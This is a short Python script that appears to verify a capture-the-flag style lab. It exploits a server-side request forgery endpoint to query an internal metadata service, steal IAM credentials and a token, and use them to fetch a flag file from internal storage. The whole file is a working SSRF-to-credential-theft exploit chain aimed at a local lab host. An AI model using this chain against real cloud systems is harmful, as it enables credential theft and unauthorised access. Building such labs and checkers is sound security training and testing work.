import json
import os
import urllib.parse
import urllib.request


def _get(proxy_url: str, lab_host: str, path: str) -> dict:
    req = urllib.request.Request(f"{proxy_url}{path}", headers={"Host": lab_host})
    with urllib.request.urlopen(req, timeout=5) as resp:
        return json.loads(resp.read().decode("utf-8"))


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "ssrf-imds.labs.localhost")

    role_resp = _get(
        proxy_url,
        lab_host,
        "/fetch?url=" + urllib.parse.quote("http://imds.internal/latest/meta-data/iam/security-credentials/", safe=""),
    )
    role = role_resp["body"].strip().splitlines()[0]

    creds_resp = _get(
        proxy_url,
        lab_host,
        "/fetch?url=" + urllib.parse.quote(f"http://imds.internal/latest/meta-data/iam/security-credentials/{role}", safe=""),
    )
    creds = json.loads(creds_resp["body"])

    loot_resp = _get(
        proxy_url,
        lab_host,
        "/fetch?url="
        + urllib.parse.quote(f"{creds['StorageEndpoint']}/internal-artifacts/flag.txt", safe="")
        + "&token="
        + urllib.parse.quote(creds["Token"], safe=""),
    )
    assert "EH{" in loot_resp["body"]


if __name__ == "__main__":
    verify()
